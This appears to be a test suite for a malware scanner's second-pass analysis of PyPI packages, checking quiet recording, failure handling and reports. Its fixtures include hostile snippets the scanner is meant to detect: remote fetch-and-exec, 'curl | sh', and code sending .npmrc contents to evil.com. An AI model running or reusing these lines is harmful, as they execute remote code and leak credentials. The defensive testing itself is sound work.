'use strict';

/**
 * The second pass on the PyPI packages: what it finds is recorded and never alerted, and whatever happens to it the
 * first pass keeps its result.
 */

const { execFile } = require('node:child_process');
const { promisify } = require('node:util');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { asyncTest, test, assert } = require('../test-utils');
const { holdWorker, pypiWideMode, pipRoot, secondPass, MARGIN_MS, TIMEOUT_MS } = require('../../src/monitor/pypi-wide.js');

const ROOT = path.join(__dirname, '..', '..');
const threat = (type, severity, file = 'setup.py') => ({ type, severity, file, message: type });

function result(riskScore, threats, more) {
  const count = severity => threats.filter(t => t.severity === severity).length;
  return { threats, summary: { riskScore, riskLevel: riskScore >= 20 ? 'HIGH' : 'LOW', total: threats.length, critical: count('CRITICAL'), high: count('HIGH'), medium: count('MEDIUM'), low: count('LOW'), analysisStatus: 'COMPLETE', ...more } };
}

const CLEAN = result(0, []);
const WEAK = result(3, [threat('suspicious_dataflow', 'MEDIUM')]);           // one signal: not reported
const FOUND = result(50, [threat('import_time_subprocess', 'CRITICAL'), threat('import_time_fetch_exec', 'CRITICAL')]);
const PARTIAL = result(0, [], { analysisStatus: 'INCONCLUSIVE' });
const HALF = result(FOUND.summary.riskScore, FOUND.threats, { analysisStatus: 'INCONCLUSIVE' });

const CASES = {
  'both-clean': { first: CLEAN, second: CLEAN },
  'found-later': { first: CLEAN, second: FOUND },
  'found-later-weak': { first: WEAK, second: FOUND },
  'found-later-partial': { first: PARTIAL, second: FOUND },
  'found-later-half': { first: WEAK, second: HALF },
  'found-first': { first: FOUND, second: CLEAN },
  // The archive is not the one of the registry, or says another version.
  'altered': { first: WEAK, second: FOUND, altered: true },
  'altered-listed': { first: CLEAN, second: FOUND, altered: true, listed: true },
  'renamed-listed': { first: WEAK, second: FOUND, renamed: true, listed: true },
  'second-hangs': { first: WEAK, second: 'hang' },
  'second-busy': { first: WEAK, second: 'busy' },
  'second-exits': { first: WEAK, second: 'exit' },
  'second-leaves': { first: WEAK, second: 'leave' },
  'second-throws': { first: WEAK, second: 'throw' },
  'second-memory': { first: WEAK, second: 'memory' },
  'second-nothing': { first: WEAK, second: 'nothing' },
  'second-partial': { first: WEAK, second: PARTIAL },
  'npm-package': { first: WEAK, second: FOUND, ecosystem: 'npm' }
};
const FAILURES = { 'second-hangs': 'timeout', 'second-busy': 'timeout', 'second-exits': 'error', 'second-leaves': 'error', 'second-throws': 'error', 'second-memory': 'memory', 'second-nothing': 'no_result', 'second-partial': 'partial' };
const QUIET = ['found-later', 'found-later-weak', 'found-later-partial', 'found-later-half'];
const UNPROVEN = { 'altered': 'integrity_mismatch', 'altered-listed': 'integrity_mismatch', 'renamed-listed': 'manifest_mismatch' };

// The real queue, with archives made in the directory given on the command line, a stub worker and no network. 45 s last two seconds.
const DRIVER = `
  const fs = require('node:fs'), path = require('node:path'), src = f => require(path.resolve('src', f));
  const [, dir, text] = process.argv, cases = JSON.parse(text), wait = globalThis.setTimeout;
  globalThis.setTimeout = (f, ms, ...a) => wait(f, ms === 45000 ? 2000 : ms, ...a);
  let archive;
  const pack = (name, root, version = '1.0.0') => {
    fs.mkdirSync(path.join(dir, root));
    for (const [file, text] of Object.entries({ 'PKG-INFO': 'Metadata-Version: 2.1\\nName: ' + name + '\\nVersion: ' + version + '\\n', 'setup.py': 'x = 1\\n', 'package.json': JSON.stringify({ name, version: '1.0.0' }) })) fs.writeFileSync(path.join(dir, root, file), text);
    archive = path.join(dir, name + '.tar.gz');
    require('node:child_process').execFileSync('tar', ['czf', name + '.tar.gz', root], { cwd: dir });
  };
  src('shared/download').downloadToFile = async (url, dest) => fs.copyFileSync(archive, dest);
  const sent = []; src('webhook').sendWebhook = async (url, data) => { sent.push(JSON.stringify(data)); };
  require('node:https').request = require('node:https').get = () => { throw new Error('no network'); };
  globalThis.fetch = async () => { throw new Error('no network'); };
  const state = src('monitor/state'), q = src('monitor/queue'), history = src('monitor/scan-history'), webhook = src('monitor/webhook');
  const days = path.join(process.env.MUADDIB_DATA_DIR, 'scan-history');
  const file = history.createScanHistory({ dir: days, freeBytes: () => 1e15 });
  const stats = { errorsByType: {}, scanned: 0, clean: 0, incomplete: 0, suspect: 0, totalTimeMs: 0, errors: 0,
    suspectByTier: { t1: 0, t1a: 0, t1b: 0, t2: 0, t3: 0 }, lastReportTime: Date.now(), lastDailyReportDate: state.getParisDateString() };
  (async () => {
    const out = {}, daily = [];
    for (const [name, c] of Object.entries(cases)) {
      pack(name, c.ecosystem ? 'package' : name + '-1.0.0', c.renamed && '2.0.0');
      const item = { name, version: '1.0.0', ecosystem: c.ecosystem || 'pypi', tarballUrl: 'https://files.pythonhosted.org/packages/' + name + '.tar.gz',
        integrity: 'sha512-' + require('node:crypto').createHash('sha512').update(c.altered ? 'another archive' : fs.readFileSync(archive)).digest('base64'), ...(c.listed && { isIOCMatch: true }) };
      const before = { ...stats }, started = Date.now();
      await history.track(item, async () => {
        await q.processQueueItem(item, stats, daily, new Set(), new Map(), Array(5000).fill({ name: 'other', version: '1.0.0', ecosystem: 'npm' }), false);
        file.scanned(item, { laneOf: () => null, seenAt: started, started }, history.verdict());
      });
      const line = state.loadScanLedger().filter(l => l.name === name);
      delete line[0].ts; delete line[0].staticMs; if (line[0].wide) delete line[0].wide.ms;
      out[name] = { lines: line.length, line: line[0], fallback: sent.filter(m => m.includes('Scan Failed for Known Malicious')).length, sent: sent.splice(0).length, failure: item._scanFailure, ms: Date.now() - started, daily: daily.some(d => d.name === name),
        counted: Object.fromEntries(['scanned', 'clean', 'incomplete', 'suspect', 'quiet', 'errors'].map(k => [k, (stats[k] || 0) - (before[k] || 0)])) };
    }
    await new Promise(r => wait(r, 300));
    file.tick();
    const read = dir => { try { return fs.readdirSync(dir, { recursive: true }).map(f => path.join(dir, String(f))).filter(f => fs.statSync(f).isFile()).map(f => f + '\\n' + fs.readFileSync(f, 'utf8')); } catch { return []; } };
    const rows = fs.readdirSync(days).flatMap(f => fs.readFileSync(path.join(days, f), 'utf8').split('\\n').filter(Boolean).map(l => JSON.parse(l)));
    for (const [name, o] of Object.entries(out)) {
      o.row = rows.find(r => r.k === 's' && r.name === name);
      for (const k of ['at', 'seen', 'start']) delete o.row[k];
      o.record = read(process.env.MUADDIB_ARCHIVE_DIR).filter(t => t.includes('"package": "' + name + '"')).map(t => JSON.parse(t.slice(t.indexOf('\\n') + 1)))[0];
      o.kept = read(process.env.MUADDIB_ARCHIVE_DIR).map(t => path.basename(t.split('\\n')[0])).filter(f => f.includes(name + '-1.0.0.')).sort();
      if (o.record) { delete o.record.timestamp; delete o.record.tarball_sha256; } // the date is in both
      const files = [...read(process.env.MUADDIB_LOG_DIR), ...read(process.env.MUADDIB_DATA_DIR)];
      o.alertFiles = files.filter(t => /alerts|detections|scan-memory|daily/.test(t.split('\\n')[0]) && t.includes(name)).map(t => path.basename(t.split('\\n')[0]).replace(/^2[\\dT-]+/, ''));
    }
    const rollup = state.computeLedgerRollup(null), report = webhook.buildDailyReportEmbed(stats, daily, rollup);
    const total = src('monitor/scan-buckets').storedCounts(state.loadScanStats().stats);
    console.log('OUT ' + JSON.stringify({ out, rollup: { ...rollup.headline, alerted: rollup.alerted, unknown: rollup.decisionUnknown }, running: src('monitor/scan-buckets').runningCounts(stats), total, fields: report.embeds[0].fields, report: JSON.stringify(report) }));
    process.exit(0);
  })().catch(e => { console.error(e); process.exit(1); });`;

async function play(mode, cases = CASES, env = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-pypi-wide-'));
  try {
    const { MUADDIB_PYPI_WIDE, ...clean } = process.env; // eslint-disable-line no-unused-vars
    const sub = name => { fs.mkdirSync(path.join(dir, name)); return path.join(dir, name); };
    let output;
    try {
      ({ stdout: output } = await promisify(execFile)(process.execPath, ['-e', DRIVER, dir, JSON.stringify(cases)], { cwd: ROOT, encoding: 'utf8', timeout: 80_000, maxBuffer: 64 << 20,
        env: { ...clean, ...(mode !== undefined && { MUADDIB_PYPI_WIDE: mode }), HOME: sub('home'), USERPROFILE: path.join(dir, 'home'), TMPDIR: sub('tmp'), TEMP: path.join(dir, 'tmp'), TMP: path.join(dir, 'tmp'),
          MUADDIB_DATA_DIR: sub('data'), MUADDIB_LOG_DIR: sub('logs'), MUADDIB_ARCHIVE_DIR: sub('archive'), MUADDIB_SCAN_LEDGER_FILE: path.join(dir, 'data', 'scan-ledger.jsonl'),
          MUADDIB_EVAL_SAMPLE_RATE: '0', MUADDIB_EVAL_NEAR_MISS_RATE: '0', MUADDIB_ARCHIVE_MIN_FREE_GB: '1', MUADDIB_LLM_ENABLED: 'false', MUADDIB_WEBHOOK_URL: 'https://discord.com/api/webhooks/1/x', MUADDIB_MONITOR_SANDBOX: 'false',
          MUADDIB_SCAN_WORKER_PATH: path.join(ROOT, 'tests/fixtures/pypi-wide-worker.js'), MUADDIB_TEST_WIDE: JSON.stringify(cases), MUADDIB_TEST_CALLS: path.join(dir, 'calls.txt'), ...env } }));
    } catch (err) { throw new Error(`${err.message}\n${String(err.stdout).slice(-1500)}\n${String(err.stderr).slice(-1500)}`); }
    const line = output.split('\n').find(l => l.startsWith('OUT '));
    const calls = fs.existsSync(path.join(dir, 'calls.txt')) ? fs.readFileSync(path.join(dir, 'calls.txt'), 'utf8').trim().split('\n') : [];
    return { ...JSON.parse(line.slice(4)), calls, output };
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}

const same = (a, b, what) => assert(JSON.stringify(a) === JSON.stringify(b), `${what}: ${JSON.stringify(a)}\ninstead of ${JSON.stringify(b)}`);
const played = new Map();
const once = mode => { if (!played.has(mode)) played.set(mode, play(mode)); return played.get(mode); };

async function runPypiWideTests() {
  for (const mode of ['off', 'quiet', undefined, 'nonsense', 'alert']) once(mode).catch(() => {}); // together; each test awaits its own
  test('PYPI WIDE: the setting: quiet by default, and for a value that is not known', () => {
    const log = console.warn, said = [];
    console.warn = text => said.push(text);
    try {
      for (const [value, expected] of [[undefined, 'quiet'], ['', 'quiet'], ['off', 'off'], [' OFF ', 'off'], ['quiet', 'quiet'], ['Alert', 'alert']]) {
        assert(pypiWideMode({ MUADDIB_PYPI_WIDE: value }) === expected, `${value}: ${pypiWideMode({ MUADDIB_PYPI_WIDE: value })}`);
      }
      assert(!said.length, said.join());
      for (const value of ['on', '1', 'alerts', 'alert;', 'constructor']) assert(pypiWideMode({ MUADDIB_PYPI_WIDE: value }) === 'quiet', value);
      const n = said.length;
      pypiWideMode({ MUADDIB_PYPI_WIDE: 'constructor' });
      assert(n === 5 && said.length === n, `said ${said.length} times`);
    } finally { console.warn = log; }
  });

  await asyncTest('PYPI WIDE: off is one pass, and its result alone', async () => {
    const off = await once('off');
    assert(!off.calls.some(c => / (second|stop) /.test(c)), off.calls.join());
    for (const [name, o] of Object.entries(off.out)) {
      const reported = name === 'found-first', partial = name === 'found-later-partial';
      assert(!('wide' in o.line) && !o.row.ws && !o.row.wide && !o.line.notDone, JSON.stringify(o));
      if (UNPROVEN[name]) continue;
      assert(o.lines === 1 && o.line.outcome === (reported ? 'suspect' : partial ? 'incomplete' : 'clean') && o.sent === Number(reported), `${name}: ${JSON.stringify(o)}`);
    }
    assert(!('quiet' in off.rollup) && !off.fields.some(f => /silencieux/.test(f.name)), 'the report changes');
  });

  for (const mode of ['quiet', undefined, 'nonsense', 'alert']) {
    await asyncTest(`PYPI WIDE: ${mode ?? 'no setting'}: what the first pass reports, and what both leave, is the same as off`, async () => {
      const off = await once('off'), on = await once(mode);
      for (const name of ['both-clean', 'found-first', 'npm-package']) {
        const [a, b] = [on, off].map(({ out }) => ({ ...out[name], ms: 0 }));
        same(a, b, name);
      }
      assert(!on.calls.some(c => /^(found-first|npm-package) second/.test(c)), 'a second pass for nothing');
      const of = name => on.calls.filter(c => c.startsWith(name + ' ')).map(c => c.split(' '));
      assert(of('found-first').some(c => c[1] === 'stop') && !of('npm-package').some(c => c[1] === 'stop'), 'the worker is left waiting, or an npm one waits');
      const both = of('both-clean');
      assert(both.length === 2 && both[0][3] === both[1][3], `another worker: ${both.join(' / ')}`);
    });
  }

  for (const mode of ['quiet', undefined, 'nonsense']) {
    await asyncTest(`PYPI WIDE: ${mode ?? 'no setting'}: what only the second pass finds is recorded apart, and never alerted`, async () => {
      const { out, rollup, running, total, fields, report } = await once(mode);
      assert(out['found-first'].sent === 1, 'no alert is seen by this test');
      for (const name of QUIET) {
        const o = out[name], first = CASES[name].first;
        assert(o.sent === 0 && !o.daily && !o.alertFiles.length, `${name} is alerted: ${o.sent} ${o.daily} ${o.alertFiles}`);
        assert(o.lines === 1 && o.line.outcome === 'suspect_quiet' && o.line.score === first.summary.riskScore, JSON.stringify(o.line));
        const half = name === 'found-later-half';
        assert((o.line.analysisStatus === 'INCONCLUSIVE') === (half || name === 'found-later-partial'), JSON.stringify(o.line));
        assert(half ? o.line.notDone?.join() === 'pypi_wide:partial' && o.row.wide === 'partial' : !o.line.notDone && !o.row.wide, `a partial second pass is not said: ${JSON.stringify(o.line)}`);
        same(o.kept, ['json', 'tgz'].map(end => `pypi-quiet@${name}-1.0.0.${end}`), 'kept');
        same(o.line.types, first.threats.map(t => t.type), 'the signals of the first pass');
        same(o.line.wide, { score: 50, tier: '1b', severity: 'HIGH', wouldAlert: true, types: ['import_time_subprocess', 'import_time_fetch_exec'], why: ['import_time_subprocess setup.py', 'import_time_fetch_exec setup.py'], firstScore: first.summary.riskScore }, 'the second pass');
        assert(!('alert' in o.line) && o.row.out === 'suspect_quiet' && !('alert' in o.row) && o.row.ws === 50 && o.row.would === 1, JSON.stringify(o.row));
        assert(o.record.quiet === true && o.record.score === 50 && o.record.priority === 'suspect_quiet' && o.record.ecosystem === 'pypi', JSON.stringify(o.record));
        same(o.counted, { scanned: 1, clean: 0, incomplete: 0, suspect: 0, quiet: 1, errors: 0 }, name);
      }
      assert(rollup.alerted === 1 && rollup.unknown === 0 && rollup.suspect === 1 && rollup.quiet === 4, JSON.stringify(rollup));
      for (const counts of [running, total]) assert(counts.quiet === 4 && counts.suspect === 1 && counts.errors === 3 && !counts.unclassified, JSON.stringify(counts));
      assert(fields.some(f => f.name === 'Suspects PyPI silencieux' && f.value === '4') && fields.find(f => f.name === 'Suspects').value === '1', JSON.stringify(fields));
      assert(!QUIET.some(name => report.includes(name)), 'the report names one');
    });
  }

  await asyncTest('PYPI WIDE: an archive that is not proven to be the release ends like with off, whatever the second pass finds', async () => {
    const off = await once('off');
    for (const mode of ['quiet', undefined, 'nonsense']) {
      const on = await once(mode);
      for (const [name, reason] of Object.entries(UNPROVEN)) {
        const [a, b] = [on, off].map(({ out }) => ({ ...out[name], ms: 0, line: { ...out[name].line }, row: { ...out[name].row } }));
        assert(b.failure === reason && b.line.outcome === 'error' && b.line.identity === reason, `off: ${JSON.stringify(b)}`);
        assert(b.fallback === Number(!!CASES[name].listed) && b.sent === b.fallback, `off: ${b.fallback} fallback alert(s) of ${b.sent}`);
        // What the second pass found is only a note on the same line.
        assert(a.line.wide?.score === 50 && a.row.ws === 50 && a.row.would === 1, `${name}: not noted: ${JSON.stringify(a.line)}`);
        for (const [o, keys] of [[a.line, ['wide']], [a.row, ['ws', 'would']]]) for (const k of keys) delete o[k];
        same(a, b, `${mode} ${name}`);
      }
    }
  });

  await asyncTest('PYPI WIDE: the evaluation sample is the same as with off, next to what the second pass keeps', async () => {
    const cases = { 'found-later': CASES['found-later'], 'found-later-weak': CASES['found-later-weak'] }, env = { MUADDIB_EVAL_SAMPLE_RATE: '1', MUADDIB_EVAL_CAPTURE_MIN_FREE_GB: '1' };
    const [off, on] = await Promise.all(['off', 'quiet'].map(mode => play(mode, cases, env)));
    for (const name of Object.keys(cases)) {
      const sample = ['json', 'tgz'].map(end => `${name}-1.0.0.${end}`);
      same(off.out[name].kept, sample, 'off');
      same(on.out[name].kept, [...sample, ...sample.map(f => 'pypi-quiet@' + f)], 'quiet');
    }
  });

  await asyncTest('PYPI WIDE: a second pass that fails keeps the result of the first one, which is then not clean', async () => {
    const off = await once('off'), quiet = await once('quiet');
    for (const [name, reason] of Object.entries(FAILURES)) {
      const a = quiet.out[name], b = off.out[name];
      assert(a.line.outcome === 'incomplete' && a.line.analysisStatus === 'INCONCLUSIVE' && a.line.notDone.join() === `pypi_wide:${reason}`, `${name}: ${JSON.stringify(a.line)}`);
      for (const key of ['score', 'types', 'maxSeverity', 'tier', 'version', 'ecosystem']) same(a.line[key], b.line[key], `${name} ${key}`);
      assert(a.lines === 1 && a.sent === 0 && a.row.wide === reason && a.row.inc === 1 && a.row.out === 'incomplete', JSON.stringify(a.row));
      same(a.counted, { scanned: 1, clean: 0, incomplete: 1, suspect: 0, quiet: 0, errors: 0 }, name);
      assert(a.ms < 15_000, `${name} holds the queue for ${a.ms} ms`);
    }
    assert(quiet.out['npm-package'].lines === 1, 'the queue stops');
  });

  await asyncTest('PYPI WIDE: alert makes it a suspect like the others', async () => {
    const { out, rollup } = await once('alert');
    for (const name of QUIET) {
      const o = out[name];
      assert(o.sent === 1 && o.daily && o.line.outcome === 'suspect' && o.line.alert === true && o.line.score === 50 && o.line.wide.wouldAlert === true, `${name}: ${JSON.stringify(o)}`);
    }
    assert(rollup.alerted === 8 && !('quiet' in rollup), JSON.stringify(rollup));
    assert(out['second-hangs'].line.notDone.join() === 'pypi_wide:timeout', 'a failure');
    assert(out['found-later-half'].line.notDone.join() === 'pypi_wide:partial', 'a partial one');
    for (const [name, reason] of Object.entries(UNPROVEN)) assert(out[name].line.outcome === 'suspect' && out[name].line.identity === reason && out[name].sent > 0, JSON.stringify(out[name]));
  });

  await asyncTest('PYPI WIDE: the first pass reads the directory that it always read, the second one what pip installs', async () => {
    const calls = (await once('quiet')).calls.filter(c => c.startsWith('found-later '));
    same(calls.map(c => c.replace(/ \d+$/, '')), ['found-later first found-later-1.0.0+package.tar.gz', 'found-later second PKG-INFO+package.json+setup.py'], 'directories');
  });

  await asyncTest('PYPI WIDE: the time left for the whole scan bounds the second pass, that never throws', async () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-pypi-wide-')), log = console.warn;
    console.warn = () => {};
    try {
      const go = (more, scan = async () => FOUND) => { let time = null; return secondPass({ release: { name: 'a', version: '1' }, first: CLEAN, dir, archive: path.join(dir, 'a'), isToolingOnly: () => false, scan: (d, t) => { time = t; return scan(); }, ...more }).then(r => ({ r, time })); };
      assert((await go({})).time === TIMEOUT_MS, 'without a limit');
      const { time } = await go({ signal: { endsAt: Date.now() + MARGIN_MS + 5000 } });
      assert(time > 4000 && time <= 5000, `${time}`);
      const late = await go({ signal: { endsAt: Date.now() + MARGIN_MS } });
      assert(late.time === null && late.r.notDone === 'pypi_wide:no_time', JSON.stringify(late));
      for (const [error, reason] of [[Object.assign(new Error('x'), { code: 'SCAN_INTERRUPTED' }), 'interrupted'], [new Error('Static scan aborted (outer timeout)'), 'aborted'], [undefined, 'error']]) {
        assert((await go({}, () => Promise.reject(error))).r.notDone === `pypi_wide:${reason}`, reason);
      }
      assert((await go({ dir: path.join(dir, 'gone') })).r.notDone === 'pypi_wide:error', 'a directory that is gone');
    } finally { console.warn = log; fs.rmSync(dir, { recursive: true, force: true }); }
  });

  test('PYPI WIDE: the directory that pip installs from', () => {
    const cases = [[['demo-1.0/PKG-INFO'], 'demo-1.0'], [['package/PKG-INFO', 'other/a'], ''], [['demo.dist-info/METADATA'], ''], [['demo.dist-info/PKG-INFO'], 'demo.dist-info'], [['demo/a', 'setup.py'], ''], [['setup.py'], '']];
    for (const [files, expected] of cases) {
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-pypi-wide-'));
      try {
        for (const f of [...files, 'package.tar.gz']) { fs.mkdirSync(path.dirname(path.join(dir, f)), { recursive: true }); fs.writeFileSync(path.join(dir, f), ''); }
        const root = path.relative(dir, pipRoot(dir, path.join(dir, 'package.tar.gz')));
        assert(root === expected, `${files}: ${root}`);
      } finally { fs.rmSync(dir, { recursive: true, force: true }); }
    }
  });

  // Nothing here is run: the text is read by the scanners.
  const { runScanInWorker } = require('../../src/monitor/queue.js');
  const JS = "const { exec } = require('child_process');\nconst https = require('https');\nhttps.get('https://example.test/a', r => r.on('data', d => exec(String(d))));\neval(Buffer.from('YWxlcnQoMSk=', 'base64').toString());\n";
  const LOADED = { 'demo/__init__.py': 'from . import _run\n', 'demo/_run.py': 'from urllib.request import urlopen\nexec(urlopen("https://example.test/a").read())\n' };
  const SOURCE = { 'PKG-INFO': 'Name: demo\nVersion: 1.0.0\n', ...LOADED, 'demo/static/app.js': JS, 'demo/a.js': "const fs = require('fs');\nconst data = fs.readFileSync('.npmrc', 'utf8');\nmodule.exports = data;\n", 'demo/b.js': "const data = require('./a');\nfetch('https://evil.com/a', { body: data });\n", 'demo/run.sh': 'curl https://example.test/a | sh\n' };

  /** Both passes with the real worker, and the second one alone, that reads everything again. */
  async function real(files, top = 'demo-1.0.0') {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-pypi-wide-')), before = process.env.MUADDIB_PYPI_WIDE;
    process.env.MUADDIB_PYPI_WIDE = 'quiet';
    try {
      for (const [name, text] of Object.entries(files)) {
        fs.mkdirSync(path.dirname(path.join(dir, top, name)), { recursive: true });
        fs.writeFileSync(path.join(dir, top, name), text);
      }
      const context = { name: 'demo', version: '1.0.0', ecosystem: 'pypi', monitorMode: true }, held = holdWorker(), root = path.join(dir, top);
      const [[first, again], alone, whole] = await Promise.all([
        runScanInWorker(dir, 40_000, context, null, held).then(async r => [r, await held.scan(root, 40_000)]),
        runScanInWorker(dir, 40_000, context), runScanInWorker(root, 40_000, { ...context, pypiWide: true })
      ]);
      const view = r => ({ threats: r.threats.map(t => JSON.stringify(t)).sort(), score: r.summary.riskScore, status: r.summary.analysisStatus, files: r.summary.fileScores });
      return { first: view(first), alone: view(alone), again: view(again), whole: view(whole) };
    } finally {
      if (before === undefined) delete process.env.MUADDIB_PYPI_WIDE; else process.env.MUADDIB_PYPI_WIDE = before;
      fs.rmSync(dir, { recursive: true, force: true });
    }
  }

  await asyncTest('PYPI WIDE: the second pass finds the same as a whole scan of the directory, and does not change the first one', async () => {
    const hook = { 'package.json': JSON.stringify({ name: 'demo', version: '1.0.0', main: 'demo/static/app.js', scripts: { postinstall: 'node demo/static/app.js' } }) };
    const cases = [[SOURCE], [{ ...SOURCE, ...hook }], [{ ...SOURCE, 'vendor/app.js': JS }], [{ ...SOURCE, 'node_modules/a/index.js': JS }], [SOURCE, 'build'], [SOURCE, 'node_modules'], [SOURCE, '']];
    for (let i = 0; i < cases.length; i++) {
      const { first, alone, again, whole } = await real(...cases[i]);
      const what = `${Object.keys(cases[i][0]).at(-1)} ${cases[i][1] ?? ''}`;
      same(first, alone, `${what}: first pass`);
      same(again, whole, `${what}: second pass`);
      assert(again.threats.some(t => t.includes('import_time_fetch_exec')) && !first.threats.some(t => t.includes('import_time_fetch_exec')), `${what}: the loaded file`);
      assert(again.threats.some(t => t.includes('app.js')) && again.threats.some(t => t.includes('run.sh')), `${what}: the other files`);
      if (!cases[i][1]) assert(again.threats.some(t => t.includes('cross_file_dataflow')), `${what}: from one file to another`);
    }
  });

  test('PYPI WIDE: what the first pass found is taken again only when the directory cannot change it', () => {
    const { BY_CONTENT, keepScan, reuseScan } = require('../../src/pipeline/kept-scan.js');
    const { getIncomplete, markIncomplete, resetCompleteness } = require('../../src/shared/completeness.js');
    const { SCANNER_NAMES } = require('../../src/pipeline/executor.js');
    assert(BY_CONTENT.every(n => SCANNER_NAMES.includes(n)) && !BY_CONTENT.some(n => /python/i.test(n)), BY_CONTENT.join());
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-pypi-wide-')), at = (...p) => path.join(dir, ...p);
    try {
      for (const d of ['demo-1.0', 'x-y-2', 'build', 'node_modules', '.git', 'demo-1.0/src', 'js-1.0', 'mods-1.0/node_modules', 'ven-1.0/vendor']) fs.mkdirSync(at(d), { recursive: true });
      fs.writeFileSync(at('js-1.0', 'package.json'), '{}');
      resetCompleteness();
      markIncomplete('analyzeAST', 'work-budget', { limit: 5, observed: 6 });
      const kept = {}, file = path.join('demo-1.0', 'a.js');
      keepScan(kept, dir, { analyzeAST: [{ type: 't', file, message: `in ${file}` }], scanPythonSource: [{ type: 'p', file }] });
      resetCompleteness();
      const again = reuseScan(kept, at('demo-1.0'));
      same(again.analyzeAST, [{ type: 't', file: 'a.js', message: 'in a.js' }], 'the paths');
      assert(kept.threats.analyzeAST[0].file === file && !('scanPythonSource' in again), 'the first pass changes, or a Python rule is not run again');
      same(getIncomplete(), [{ component: 'analyzeAST', reason: 'work-budget', limit: 5, observed: 6 }], 'what was not read entirely');
      assert(reuseScan(kept, dir) && reuseScan(kept, at('x-y-2')), 'the same directory, or the one of a release');
      for (const other of ['build', 'node_modules', '.git', 'demo-1.0/src', 'js-1.0', 'mods-1.0', 'ven-1.0', '..']) assert(reuseScan(kept, at(other)) === null, other);
      assert(reuseScan({}, dir) === null && reuseScan(undefined, dir) === null, 'nothing kept');
    } finally { resetCompleteness(); fs.rmSync(dir, { recursive: true, force: true }); }
  });

  await asyncTest('PYPI WIDE: a worker that is stopped during the second pass leaves the live ones, and says why', async () => {
    const before = { ...process.env }, dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-pypi-wide-'));
    Object.assign(process.env, { MUADDIB_PYPI_WIDE: 'quiet', MUADDIB_SCAN_WORKER_PATH: path.join(ROOT, 'tests/fixtures/pypi-wide-worker.js'), MUADDIB_TEST_WIDE: JSON.stringify({ a: { first: CLEAN, second: 'hang' } }), MUADDIB_TEST_CALLS: path.join(dir, 'calls') });
    try {
      const { terminateAllWorkers } = require('../../src/monitor/queue.js');
      const start = async (...args) => { const held = holdWorker(); await runScanInWorker(dir, 20_000, { name: 'a' }, null, held); return held.scan(dir, 20_000, ...args).then(() => 'done', e => e.code || e.message); };
      const controller = new AbortController(), stopped = start(controller.signal);
      setTimeout(() => controller.abort(), 700);
      assert(await stopped === 'second pass aborted', await stopped);
      await new Promise(r => setTimeout(r, 300));
      assert(terminateAllWorkers() === 0, 'a stopped worker is still counted');
      const killed = start();
      await new Promise(r => setTimeout(r, 700));
      assert(terminateAllWorkers() === 1 && await killed === 'SCAN_INTERRUPTED', `${await killed}`);
      process.env.MUADDIB_PYPI_WIDE = 'off';
      assert(holdWorker() === null, 'off holds a worker');
    } finally {
      for (const k of ['MUADDIB_PYPI_WIDE', 'MUADDIB_SCAN_WORKER_PATH', 'MUADDIB_TEST_WIDE', 'MUADDIB_TEST_CALLS']) if (k in before) process.env[k] = before[k]; else delete process.env[k];
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
}

module.exports = { runPypiWideTests };
